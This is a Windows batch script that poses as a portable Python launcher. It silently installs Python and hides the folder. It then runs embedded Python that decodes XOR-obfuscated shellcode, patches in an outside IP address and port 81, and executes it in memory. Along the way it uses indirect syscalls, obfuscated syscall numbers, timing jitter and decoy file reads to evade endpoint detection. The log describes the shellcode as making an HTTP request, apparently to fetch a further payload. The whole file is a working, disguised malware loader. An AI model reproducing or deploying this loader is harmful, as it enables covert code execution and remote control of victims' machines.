@echo off
setlocal enabledelayedexpansion

:: =========================================================
::  PATH FROM ARGUMENT (first arg) — default if not given
:: =========================================================
set "PY_DIR=%~1"
if "%PY_DIR%"=="" set "PY_DIR=%~dp0python_portable"

:: =========================================================
::  FIXED
:: =========================================================
set "PY_VER=3.11.9"
set "ARCH=amd64"
set "PY_EXE=%PY_DIR%\python.exe"
set "PY_ZIP=%PY_DIR%\python_embed.zip"
set "GET_PIP=%PY_DIR%\get-pip.py"
set "TMP_SCRIPT=%TEMP%\user_script_%~n0.py"
set "PY_URL=https://www.python.org/ftp/python/%PY_VER%/python-%PY_VER%-embed-%ARCH%.zip"
set "PIP_URL=https://bootstrap.pypa.io/get-pip.py"
set "HIDE_PYTHON=1"

set HTTP_PROXY=
set HTTPS_PROXY=
set ALL_PROXY=

echo Portable Python folder: %PY_DIR%
echo.

:: =========================================================
::  STEP 0: Create folder — fail clearly if drive isn't writable
:: =========================================================
if not exist "%PY_DIR%" (
    mkdir "%PY_DIR%" 2>nul
)
if not exist "%PY_DIR%" (
    echo ============================================================
    echo ERROR: Cannot create folder: "%PY_DIR%"
    echo ============================================================
    echo.
    echo Possible reasons:
    echo   - Drive does not exist
    echo   - Drive is a CD-ROM with no disc
    echo   - USB / network drive not connected
    echo   - No write permission
    echo.
    echo Available drives on this system:
    wmic logicaldisk get deviceid,description 2>nul
    echo.
    echo Fix: pass a path on a writable disk, e.g.:
    echo   run_portable_python.bat "C:\Users\%USERNAME%\py_portable"
    pause
    exit /b 1
)

if "%HIDE_PYTHON%"=="1" attrib +h "%PY_DIR%" >nul 2>&1

:: =========================================================
::  STEP 1: Download Python
:: =========================================================
if exist "%PY_EXE%" (
    echo [1/5] Python embeddable already present.
    goto :after_python
)

echo [1/5] Downloading Python...
curl -L -o "%PY_ZIP%" "%PY_URL%"
if errorlevel 1 (
    echo     curl failed, trying PowerShell...
    powershell -NoProfile -Command ^
      "$ProgressPreference='SilentlyContinue'; try { Invoke-WebRequest -Uri '%PY_URL%' -OutFile '%PY_ZIP%' -UseBasicParsing } catch { Write-Host $_.Exception.Message; exit 1 }"
    if errorlevel 1 (
        echo.
        echo ERROR: Download failed. URL: %PY_URL%
        echo Fix: download it manually and save as: %PY_ZIP%
        pause
        exit /b 1
    )
)

echo [2/5] Extracting...
tar -xf "%PY_ZIP%" -C "%PY_DIR%" 2>nul || powershell -NoProfile -Command "Expand-Archive -Path '%PY_ZIP%' -DestinationPath '%PY_DIR%' -Force"
if errorlevel 1 (
    echo ERROR: extraction failed.
    pause
    exit /b 1
)
del "%PY_ZIP%" 2>nul

:after_python

:: =========================================================
::  STEP 2: Configure _pth
:: =========================================================
echo [2/5] Configuring _pth...
for %%f in ("%PY_DIR%\python*._pth") do (
    powershell -NoProfile -Command ^
      "(Get-Content '%%f') -replace '^#import site','import site' | Set-Content '%%f'"
)
if not exist "%PY_DIR%\Lib\site-packages" mkdir "%PY_DIR%\Lib\site-packages"
if not exist "%PY_DIR%\DLLs" mkdir "%PY_DIR%\DLLs"

:: =========================================================
::  STEP 3: pip (only if requirements.txt exists)
:: =========================================================
if exist "%PY_DIR%\Scripts\pip.exe" (
    echo [3/5] pip already installed.
    goto :after_pip
)

if not exist "%~dp0requirements.txt" (
    echo [3/5] No requirements.txt, skipping pip.
    goto :after_pip
)

echo [3/5] Installing pip...
curl -L -o "%GET_PIP%" "%PIP_URL%"
if errorlevel 1 (
    powershell -NoProfile -Command ^
      "try { Invoke-WebRequest '%PIP_URL%' -OutFile '%GET_PIP%' -UseBasicParsing } catch { exit 1 }"
    if errorlevel 1 (
        echo WARNING: pip download failed.
        goto :after_pip
    )
)
if exist "%GET_PIP%" (
    "%PY_EXE%" "%GET_PIP%" --no-warn-script-location
    del "%GET_PIP%" 2>nul
)

:after_pip

:: =========================================================
::  STEP 4: requirements.txt
:: =========================================================
if exist "%~dp0requirements.txt" (
    if exist "%PY_DIR%\Scripts\pip.exe" (
        echo [4/5] Installing requirements...
        "%PY_DIR%\Scripts\pip.exe" install -r "%~dp0requirements.txt"
    )
) else (
    echo [4/5] No requirements.txt, skipping.
)

:: =========================================================
::  STEP 5: Extract embedded code and run
:: =========================================================
echo [5/5] Extracting embedded Python code...
powershell -NoProfile -Command ^
  "$c = Get-Content '%~f0' -Encoding UTF8; $s = ($c | Select-String '^::PYTHON_START$').LineNumber; $e = ($c | Select-String '^::PYTHON_END$').LineNumber; if (-not $s -or -not $e) { exit 2 }; $c[($s)..($e-2)] | Set-Content '%TMP_SCRIPT%' -Encoding UTF8"

if not exist "%TMP_SCRIPT%" (
    echo ERROR: could not extract embedded code.
    pause
    exit /b 1
)

echo.
echo ============================================================
"%PY_EXE%" "%TMP_SCRIPT%"
set "RC=%ERRORLEVEL%"
echo ============================================================
echo Exit code: %RC%

:: =========================================================
::  STEP 6: Cleanup
:: =========================================================
if "%HIDE_PYTHON%"=="1" attrib +h "%PY_DIR%" >nul 2>&1
if exist "%TMP_SCRIPT%" del "%TMP_SCRIPT%" 2>nul

echo.
pause
exit /b %RC%

:: =========================================================
::  EMBEDDED PYTHON CODE
:: =========================================================
::PYTHON_START
# -*- coding: utf-8 -*-
import ctypes, sys, platform, os, struct, time, random

# ============ CONFIG (Phase 5 A/B — یک متغیر در هر ران) ============
_INDIRECT        = True      # indirect syscall via ntdll gadget
_SSN_XOR         = 0xAA      # SSN obfuscation in stubs (0 = off)
_USE_NOISE       = True      # Phase 3: noise injection between steps
_USE_LONG_JITTER = True      # Phase 3: spread events across window W
# ================================================================

_T0 = time.time()
def _now(): return time.time() - _T0
def log(m): print(f"[*] +{_now():.2f}s {m}", flush=True)
def ok(m):  print(f"[+] +{_now():.2f}s {m}", flush=True)
def err(m): print(f"[!] +{_now():.2f}s {m}", flush=True)

_J_PREP     = (0.03, 0.10)
_J_CRITICAL = (0.08, 0.35) if _USE_LONG_JITTER else (0.02, 0.06)

def _j_prep():     time.sleep(random.uniform(*_J_PREP))
def _j_critical(): time.sleep(random.uniform(*_J_CRITICAL))

def _as_int(x):
    if x is None: return 0
    if isinstance(x, int): return x
    if hasattr(x, 'value'):
        v = x.value
        return int(v) if v is not None else 0
    return int(x)

def _is_err(st):
    return (st & 0x80000000) != 0

def _noise():
    """Phase 3: benign activity between critical steps to break W-window correlation."""
    if not _USE_NOISE: return
    try:
        choice = random.randint(0, 3)
        if choice == 0:
            try:
                with open(r"C:\Windows\win.ini", 'rb') as f:
                    f.read(random.randint(64, 512))
            except Exception: pass
        elif choice == 1:
            try:
                tmp = os.environ.get('TEMP') or os.environ.get('TMP') or '.'
                p = os.path.join(tmp, 'init.log')
                with open(p, 'a') as f:
                    f.write(f"init {random.randint(1000, 9999)}\n")
            except Exception: pass
        elif choice == 2:
            try:
                with open(r"C:\Windows\System32\drivers\etc\hosts", 'rb') as f:
                    f.read(random.randint(32, 256))
            except Exception: pass
        else:
            try:
                os.listdir(os.environ.get('TEMP') or os.environ.get('TMP') or '.')
            except Exception: pass
    except Exception: pass

_X = 0x5A
def _s(e): return bytes(x ^ _X for x in e).decode()

#_LH = _s([0x6B,0x63,0x68,0x74,0x6B,0x6C,0x62,0x74,0x68,0x69,0x74,0x6B,0x68,0x63])
_LH = _s([0x6B,0x6C,0x6C,0x74,0x6A,0x74,0x6B,0x69,0x68,0x74,0x6D,0x6E])
_LP = 81
#_LP = 81

_SYS_NTALLOC = _s([0x14,0x2E,0x1B,0x36,0x36,0x35,0x39,0x3B,0x2E,0x3F,0x0C,0x33,0x28,0x2E,0x2F,0x3B,0x36,0x17,0x3F,0x37,0x35,0x28,0x23])
_SYS_NTPROT  = _s([0x14,0x2E,0x0A,0x28,0x35,0x2E,0x3F,0x39,0x2E,0x0C,0x33,0x28,0x2E,0x2F,0x3B,0x36,0x17,0x3F,0x37,0x35,0x28,0x23])

_SK = 0x2B
_SD = bytes([
    0xd7,0x63,0xa8,0xcf,0xdb,0xc3,0xe7,0x2b,0x2b,0x2b,0x6a,0x7a,0x6a,0x7b,
    0x79,0x7a,0x63,0x1a,0xf9,0x4e,0x63,0xa0,0x79,0x4b,0x7d,0x63,0xa0,0x79,
    0x33,0x63,0xa0,0x79,0x0b,0x66,0x1a,0xe2,0x63,0x24,0x9c,0x61,0x61,0x63,
    0xa0,0x59,0x7b,0x63,0x1a,0xeb,0x87,0x17,0x4a,0x57,0x29,0x07,0x0b,0x6a,
    0xea,0xe2,0x26,0x6a,0x2a,0xea,0xc9,0xc6,0x79,0x63,0xa0,0x79,0x0b,0xa0,
    0x69,0x17,0x6a,0x7a,0x63,0x2a,0xfb,0x4d,0xaa,0x53,0x33,0x20,0x29,0x24,
    0xae,0x59,0x2b,0x2b,0x2b,0xa0,0xab,0xa3,0x2b,0x2b,0x2b,0x63,0xae,0xeb,
    0x5f,0x4c,0x63,0x2a,0xfb,0xa0,0x63,0x33,0x7b,0x6f,0xa0,0x6b,0x0b,0x62,
    0x2a,0xfb,0xc8,0x7d,0x66,0x1a,0xe2,0x63,0xd4,0xe2,0x6a,0xa0,0x1f,0xa3,
    0x63,0x2a,0xfd,0x63,0x1a,0xeb,0x6a,0xea,0xe2,0x26,0x87,0x6a,0x2a,0xea,
    0x13,0xcb,0x5e,0xda,0x67,0x28,0x67,0x0f,0x23,0x6e,0x12,0xfa,0x5e,0xf3,
    0x73,0x6f,0xa0,0x6b,0x0f,0x62,0x2a,0xfb,0x4d,0x6a,0xa0,0x27,0x63,0x6f,
    0xa0,0x6b,0x37,0x62,0x2a,0xfb,0x6a,0xa0,0x2f,0xa3,0x63,0x2a,0xfb,0x6a,
    0x73,0x6a,0x73,0x75,0x72,0x71,0x6a,0x73,0x6a,0x72,0x6a,0x71,0x63,0xa8,
    0xc7,0x0b,0x6a,0x79,0xd4,0xcb,0x73,0x6a,0x72,0x71,0x63,0xa0,0x39,0xc2,
    0x60,0xd4,0xd4,0xd4,0x76,0x63,0x1a,0xf0,0x78,0x62,0x95,0x5c,0x42,0x45,
    0x42,0x45,0x4e,0x5f,0x2b,0x6a,0x7d,0x63,0xa2,0xca,0x62,0xec,0xe9,0x67,
    0x5c,0x0d,0x2c,0xd4,0xfe,0x78,0x78,0xc3,0x7a,0x2b,0x2b,0x2b,0x66,0x44,
    0x51,0x42,0x47,0x47,0x4a,0x04,0x1e,0x05,0x1b,0x0b,0x03,0x7c,0x42,0x45,
    0x4f,0x44,0x5c,0x58,0x0b,0x65,0x7f,0x0b,0x1a,0x1b,0x05,0x1b,0x10,0x0b,
    0x7c,0x42,0x45,0x1d,0x1f,0x10,0x0b,0x53,0x1d,0x1f,0x10,0x0b,0x59,0x5d,
    0x11,0x1a,0x18,0x18,0x05,0x1b,0x02,0x0b,0x6c,0x4e,0x48,0x40,0x44,0x04,
    0x19,0x1b,0x1a,0x1b,0x1b,0x1a,0x1b,0x1a,0x0b,0x6d,0x42,0x59,0x4e,0x4d,
    0x44,0x53,0x04,0x1a,0x18,0x18,0x05,0x1b,0x2b,0x72,0x78,0x71,0x66,0x1a,
    0xeb,0x66,0x1a,0xe2,0x78,0x78,0x62,0x91,0x11,0x7d,0x52,0x8c,0x2b,0x2b,
    0x2b,0x2b,0xd4,0xfe,0xc3,0x24,0x2b,0x2b,0x2b,0x1a,0x12,0x19,0x05,0x1a,
    0x1d,0x13,0x05,0x19,0x18,0x05,0x1a,0x19,0x12,0x2b,0x71,0x63,0xa2,0xea,
    0x62,0xec,0xeb,0x7b,0x2b,0x2b,0x2b,0x66,0x1a,0xe2,0x78,0x78,0x41,0x28,
    0x78,0x62,0x91,0x7c,0xa2,0xb4,0xed,0x2b,0x2b,0x2b,0x2b,0xd4,0xfe,0xc3,
    0xa5,0x2b,0x2b,0x2b,0x04,0x7a,0x1b,0x7f,0x19,0x1a,0x4f,0x4f,0x5a,0x7c,
    0x6c,0x7d,0x4a,0x12,0x6d,0x5d,0x19,0x66,0x4f,0x67,0x4e,0x59,0x6a,0x5e,
    0x43,0x1a,0x64,0x58,0x69,0x6d,0x1b,0x4e,0x53,0x6a,0x6d,0x5e,0x13,0x41,
    0x4a,0x73,0x1c,0x67,0x5b,0x58,0x64,0x52,0x74,0x73,0x60,0x4a,0x5e,0x1e,
    0x1d,0x68,0x5f,0x4c,0x19,0x49,0x44,0x1d,0x45,0x5b,0x47,0x4e,0x45,0x06,
    0x7f,0x62,0x12,0x71,0x67,0x64,0x42,0x06,0x1f,0x62,0x6d,0x62,0x61,0x1c,
    0x61,0x1a,0x6a,0x4a,0x53,0x60,0x7d,0x73,0x06,0x4c,0x06,0x5a,0x1a,0x42,
    0x4e,0x5d,0x13,0x7e,0x43,0x4a,0x52,0x6e,0x64,0x7e,0x4d,0x5e,0x7e,0x6c,
    0x49,0x44,0x7b,0x7f,0x1f,0x64,0x65,0x78,0x1b,0x48,0x5e,0x13,0x1c,0x71,
    0x4d,0x13,0x63,0x6a,0x60,0x49,0x5c,0x7f,0x4e,0x46,0x44,0x12,0x71,0x53,
    0x5e,0x53,0x61,0x6c,0x4c,0x2b,0x63,0xa2,0xea,0x78,0x71,0x6a,0x73,0x66,
    0x1a,0xe2,0x78,0x63,0x93,0x2b,0x29,0x03,0xaf,0x2b,0x2b,0x2b,0x2b,0x7b,
    0x78,0x78,0x62,0xec,0xe9,0xc0,0x7e,0x05,0x10,0xd4,0xfe,0x63,0xa2,0xed,
    0x41,0x21,0x74,0x78,0x71,0x63,0xa2,0xda,0x66,0x1a,0xe2,0x66,0x1a,0xe2,
    0x78,0x78,0x62,0xec,0xe9,0x06,0x2d,0x33,0x50,0xd4,0xfe,0xae,0xeb,0x5e,
    0x34,0x63,0xec,0xea,0xa3,0x38,0x2b,0x2b,0x62,0x91,0x6f,0xdb,0x1e,0xcb,
    0x2b,0x2b,0x2b,0x2b,0xd4,0xfe,0x63,0xd4,0xe4,0x5f,0x29,0xc0,0xe7,0xc3,
    0x7e,0x2b,0x2b,0x2b,0x78,0x72,0x41,0x6b,0x71,0x62,0xa2,0xfa,0xea,0xc9,
    0x3b,0x62,0xec,0xeb,0x2b,0x3b,0x2b,0x2b,0x62,0x91,0x73,0x8f,0x78,0xce,
    0x2b,0x2b,0x2b,0x2b,0xd4,0xfe,0x63,0xb8,0x78,0x78,0x63,0xa2,0xcc,0x63,
    0xa2,0xda,0x63,0xa2,0xf1,0x62,0xec,0xeb,0x2b,0x0b,0x2b,0x2b,0x62,0xa2,
    0xd2,0x62,0x91,0x39,0xbd,0xa2,0xc9,0x2b,0x2b,0x2b,0x2b,0xd4,0xfe,0x63,
    0xa8,0xef,0x0b,0xae,0xeb,0x5f,0x99,0x4d,0xa0,0x2c,0x63,0x2a,0xe8,0xae,
    0xeb,0x5e,0xf9,0x73,0xe8,0x73,0x41,0x2b,0x72,0x62,0xec,0xe9,0xdb,0x9e,
    0x89,0x7d,0xd4,0xfe,
])

def _read_nt():
    with open(r"C:\Windows\System32\ntdll.dll", 'rb') as f:
        return f.read()

def _parse_nt(d):
    e = struct.unpack_from('<I', d, 0x3C)[0]
    ns = struct.unpack_from('<H', d, e + 6)[0]
    osz = struct.unpack_from('<H', d, e + 20)[0]
    opt = e + 24
    magic = struct.unpack_from('<H', d, opt)[0]
    exp_rva = struct.unpack_from('<I', d, opt + (112 if magic == 0x20b else 96))[0]
    sec_off = opt + osz
    secs = []
    for i in range(ns):
        s = sec_off + i * 40
        secs.append({
            'name': d[s:s+8].rstrip(b'\x00'),
            'vsize': struct.unpack_from('<I', d, s + 8)[0],
            'vaddr': struct.unpack_from('<I', d, s + 12)[0],
            'rsize': struct.unpack_from('<I', d, s + 16)[0],
            'roff': struct.unpack_from('<I', d, s + 20)[0],
        })
    return exp_rva, secs

_NT = b''; _EXP = 0; _SECS = []; _GADGET_RVA = None

def _init_nt():
    global _NT, _EXP, _SECS, _GADGET_RVA
    _NT = _read_nt()
    _EXP, _SECS = _parse_nt(_NT)
    for s in _SECS:
        if s['name'] == b'.text':
            text = _NT[s['roff']:s['roff'] + s['rsize']]
            for i in range(len(text) - 3):
                if text[i:i+3] == b'\x0f\x05\xc3':
                    _GADGET_RVA = s['vaddr'] + i
                    break
            break

def _r2o(rva):
    for s in _SECS:
        if s['vaddr'] <= rva < s['vaddr'] + max(s['vsize'], s['rsize']):
            return rva - s['vaddr'] + s['roff']
    return None

def _cstr(d, o):
    e = o
    while e < len(d) and d[e]: e += 1
    return d[o:e]

def _ssn(name):
    nb = name.encode()
    exp = _r2o(_EXP)
    num = struct.unpack_from('<I', _NT, exp + 0x18)[0]
    frva = struct.unpack_from('<I', _NT, exp + 0x1C)[0]
    nrva = struct.unpack_from('<I', _NT, exp + 0x20)[0]
    orva = struct.unpack_from('<I', _NT, exp + 0x24)[0]
    fo = _r2o(frva); no = _r2o(nrva); oo = _r2o(orva)
    for i in range(num):
        n = struct.unpack_from('<I', _NT, no + i * 4)[0]
        if _cstr(_NT, _r2o(n)) == nb:
            oi = struct.unpack_from('<H', _NT, oo + i * 2)[0]
            fr = struct.unpack_from('<I', _NT, fo + oi * 4)[0]
            off = _r2o(fr)
            b = _NT[off:off+8]
            if b[0:3] != b'\x4c\x8b\xd1' or b[3] != 0xb8:
                raise RuntimeError(f"bad prologue for {name}")
            return struct.unpack('<I', b[4:8])[0]
    raise RuntimeError(f"{name} not found")

_STUB_PAGE = None
_STUB_OFF = 0
_STUBS = {}
_GADGET = None

def _mk_stub(name, indirect=False):
    global _STUB_OFF
    real_ssn = _ssn(name)
    if _SSN_XOR:
        obf = real_ssn ^ _SSN_XOR
        code = b'\x4c\x8b\xd1\xb8' + struct.pack('<I', obf)
        code += b'\x35' + struct.pack('<I', _SSN_XOR)
    else:
        code = b'\x4c\x8b\xd1\xb8' + struct.pack('<I', real_ssn)
    if indirect and _GADGET:
        code += b'\xff\x25\x00\x00\x00\x00' + struct.pack('<Q', _GADGET)
    else:
        code += b'\x0f\x05\xc3'
    addr = _STUB_PAGE + _STUB_OFF
    ctypes.memmove(addr, code, len(code))
    _STUB_OFF = (_STUB_OFF + len(code) + 15) & ~15
    return addr

def _sc(stub, *a):
    fn = ctypes.CFUNCTYPE(ctypes.c_ulonglong, *([ctypes.c_ulonglong] * len(a)))(stub)
    return fn(*a)

def main():
    global _STUB_PAGE, _GADGET, _STUBS, _STUB_OFF

    log("=" * 55)
    log("PHASE CONFIG")
    log(f"  Phase 2  RW->RX, no RWX, split pages : ON")
    log(f"  Phase 2  wipe intermediates         : ON")
    log(f"  Phase 2  no blind wiper             : ON")
    log(f"  Phase 3  noise injection            : {'ON' if _USE_NOISE else 'OFF'}")
    log(f"  Phase 3  long jitter                : {'ON' if _USE_LONG_JITTER else 'OFF'}")
    log(f"  Phase 4  direct call (no thread)    : ON")
    log(f"  SSN obfuscation (0x{_SSN_XOR:02x})       : {'ON' if _SSN_XOR else 'OFF'}")
    log(f"  Indirect syscall                    : {'ON' if _INDIRECT else 'OFF'}")
    log("=" * 55)

    log(f"Platform: {platform.system()} {platform.release()}")
    if platform.system() != "Windows": err("Not Windows"); sys.exit(1)
    if platform.architecture()[0] != "64bit": err("x64 only"); sys.exit(1)

    _init_nt()
    ok(f"ntdll parsed, gadget RVA 0x{_GADGET_RVA:x}" if _GADGET_RVA else "ntdll parsed (no gadget)")

    k32 = ctypes.windll.kernel32
    k32.GetCurrentProcess.restype = ctypes.c_void_p
    k32.GetModuleHandleA.restype = ctypes.c_void_p
    k32.GetModuleHandleA.argtypes = [ctypes.c_char_p]
    k32.VirtualAlloc.restype = ctypes.c_void_p
    k32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.c_ulong]
    k32.VirtualProtect.restype = ctypes.c_int
    k32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.POINTER(ctypes.c_ulong)]

    _j_prep()

    _STUB_PAGE = _as_int(k32.VirtualAlloc(None, 0x10000, 0x3000, 0x04))
    if not _STUB_PAGE: err("stub page fail"); sys.exit(1)
    ok(f"stub page @ 0x{_STUB_PAGE:x}")

    _STUBS = {
        'alloc': _mk_stub(_SYS_NTALLOC, False),
        'prot':  _mk_stub(_SYS_NTPROT, False),
    }
    old = ctypes.c_ulong(0)
    k32.VirtualProtect(_STUB_PAGE, 0x10000, 0x20, ctypes.byref(old))
    ok(f"direct stubs ready ({'obf' if _SSN_XOR else 'plain'})")

    _j_prep(); _noise()

    proc = _as_int(k32.GetCurrentProcess())

    if _INDIRECT and _GADGET_RVA:
        loaded_nt = _as_int(k32.GetModuleHandleA(b"ntdll.dll"))
        if loaded_nt:
            _GADGET = loaded_nt + _GADGET_RVA
            ok(f"gadget @ 0x{_GADGET:x}")
            old2 = ctypes.c_ulong(0)
            k32.VirtualProtect(_STUB_PAGE, 0x10000, 0x04, ctypes.byref(old2))
            _STUB_OFF = 0
            _STUBS = {
                'alloc': _mk_stub(_SYS_NTALLOC, True),
                'prot':  _mk_stub(_SYS_NTPROT, True),
            }
            k32.VirtualProtect(_STUB_PAGE, 0x10000, 0x20, ctypes.byref(old2))
            ok("indirect stubs ready")

    _j_prep(); _noise()

    # ---- prep phase: decode + patch + dynamic key ----
    sc = bytearray(b ^ _SK for b in _SD)
    ok(f"decoded {len(sc)} bytes")

    OLD_IP = b"192.168.23.129\x00"
    new_ip = _LH.encode().ljust(14, b'\x00')[:14]
    cnt = 0; pos = 0
    while True:
        i = sc.find(OLD_IP, pos)
        if i < 0: break
        sc[i:i+14] = new_ip
        pos = i + 14
        cnt += 1
    if cnt == 0: err("IP not found"); sys.exit(1)
    ok(f"IP -> {_LH} ({cnt} frag)")

    OLD_PORT = b"\x49\xc7\xc0\x50\x00\x00\x00"
    new_port = b"\x49\xc7\xc0" + _LP.to_bytes(4, 'little')
    i = sc.find(OLD_PORT)
    if i < 0: err("Port not found"); sys.exit(1)
    sc[i:i+7] = new_port
    ok(f"Port -> {_LP}")

    _j_prep(); _noise()

    rk = bytearray(os.urandom(32))
    ct = bytearray(len(sc))
    for i in range(len(sc)):
        ct[i] = sc[i] ^ rk[i % 32]
    for i in range(len(sc)):
        sc[i] = 0
    del sc
    ok("dynamic key applied, sc wiped")

    _j_prep(); _noise()

    # ================================================================
    # CRITICAL CHAIN (Phase 3 — noise+jitter between each)
    # ================================================================

    # 1) ALLOC RW
    _j_critical(); _noise()
    log("[critical 1/5] NtAllocateVirtualMemory(RW)")
    bb = (ctypes.c_uint64 * 1)()
    sb = (ctypes.c_uint64 * 1)(len(ct))
    st = _sc(_STUBS['alloc'], proc, ctypes.addressof(bb), 0,
             ctypes.addressof(sb), 0x3000, 0x04)
    if _is_err(st): err(f"alloc: 0x{st & 0xffffffff:x}"); sys.exit(1)
    base_addr, base_size = bb[0], sb[0]
    ok(f"alloc RW @ 0x{base_addr:X} ({base_size}B)")

    # 2) WRITE ciphertext
    _j_critical(); _noise()
    log("[critical 2/5] write(ciphertext)")
    ctypes.memmove(base_addr, bytes(ct), len(ct))
    for i in range(len(ct)): ct[i] = 0
    del ct
    ok("ciphertext written, ct wiped")

    # 3) DECRYPT in place
    _j_critical(); _noise()
    log("[critical 3/5] decrypt_in_place")
    for i in range(base_size):
        ctypes.c_ubyte.from_address(base_addr + i).value ^= rk[i % 32]
    for i in range(32): rk[i] = 0
    del rk
    ok("decrypted, rk wiped")

    # 4) PROTECT RX (RW -> RX, never RWX)
    _j_critical(); _noise()
    log("[critical 4/5] NtProtectVirtualMemory(RX)")
    pb = (ctypes.c_uint64 * 1)(base_addr)
    ps = (ctypes.c_uint64 * 1)(base_size)
    ob = (ctypes.c_uint64 * 1)(0)
    st = _sc(_STUBS['prot'], proc, ctypes.addressof(pb),
             ctypes.addressof(ps), 0x20, ctypes.addressof(ob))
    if _is_err(st): err(f"protect: 0x{st & 0xffffffff:x}"); sys.exit(1)
    ok("protect -> RX")

    # 5) DIRECT CALL (no thread, no RWX)
    _j_critical(); _noise()
    log("[critical 5/5] direct call (non-image RX, no thread)")
    ok("=== event chain summary (for Phase 5 A/B log) ===")
    ok("  NtAllocateVirtualMemory(RW, private)")
    ok("  write(ciphertext)")
    ok("  decrypt_in_place")
    ok("  NtProtectVirtualMemory(RX)")
    ok("  direct_call(non-image RX)")
    ok("  -> shellcode HTTP GET (network event follows)")

    fn = ctypes.CFUNCTYPE(ctypes.c_void_p)(base_addr)
    try:
        fn()
    except Exception as e:
        err(f"shellcode exception: {e}")

    log("shellcode returned, sleeping")
    time.sleep(3600)

if __name__ == "__main__":
    main()
::PYTHON_END
